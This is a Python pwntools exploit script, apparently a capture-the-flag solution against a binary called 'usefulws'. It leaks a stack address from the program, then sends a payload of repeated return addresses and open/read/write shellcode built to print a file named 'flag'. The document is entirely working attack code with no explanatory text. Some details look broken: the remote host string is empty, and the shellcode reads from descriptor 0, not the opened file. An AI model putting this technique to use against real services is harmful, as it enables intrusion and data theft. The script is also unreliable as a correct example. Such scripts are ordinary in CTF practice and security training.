from pwn import *

exe = ELF("./usefulws", checksec=True)

context.binary = exe

CMD = ""

gdbscript = """
decompiler connect
ida-types sync
# b *executor+146
"""

args.REMOTE = True
# args.DEBUG = True

ELF.binsh = lambda self: next(self.search(b"/bin/sh\x00"))
ifb = lambda x: int.from_bytes(x, "little")
sb = lambda x: str(x).encode()

ru  = lambda *x, **y: r.recvuntil(*x, **y)
rl  = lambda *x, **y: r.recvline(*x, **y)
rc  = lambda *x, **y: r.recv(*x, **y)
rcn = lambda *x, **y: r.recvn(*x, **y)
sla = lambda *x, **y: r.sendlineafter(*x, **y)
sa  = lambda *x, **y: r.sendafter(*x, **y)
sl  = lambda *x, **y: r.sendline(*x, **y)
sn  = lambda *x, **y: r.send(*x, **y)

def conn():
    global r
    if args.REMOTE:
        r = remote(CMD.split()[-2], int(CMD.split()[-1]), ssl=("--ssl" in CMD))
    elif args.DEBUG:
        r = gdb.debug(exe.path, gdbscript, aslr=False)
    else:
        r = process(exe.path)

def leak_stack():
    sla(b"> ", b"4")
    ru(b"gift: 0x")
    
    exe.stack = int(rl(), 16)
    log.success(f"LEAKED STACK: {hex(exe.stack)}")

def send_shellcode():
    size = 0x900
    off = 0x200
    
    shellcode = shellcraft.amd64.linux.open("flag") \
        + shellcraft.amd64.linux.read(0, exe.stack, 59)  \
        + shellcraft.amd64.linux.write(1, exe.stack, 59) \
        + shellcraft.amd64.linux.exit(1)
    
    payload = pack(exe.stack + off) * (off // 8) \
        + asm(shellcode).ljust(152, b"\x90")

    payload += pack(exe.stack + off) * ((size - len(payload)) // 8)
    sla(b"shellcode: ", payload)
    
def main():
    conn()
    
    leak_stack()
    send_shellcode()
    
    r.interactive()
    r.close()
    
if __name__ == "__main__":
    main()
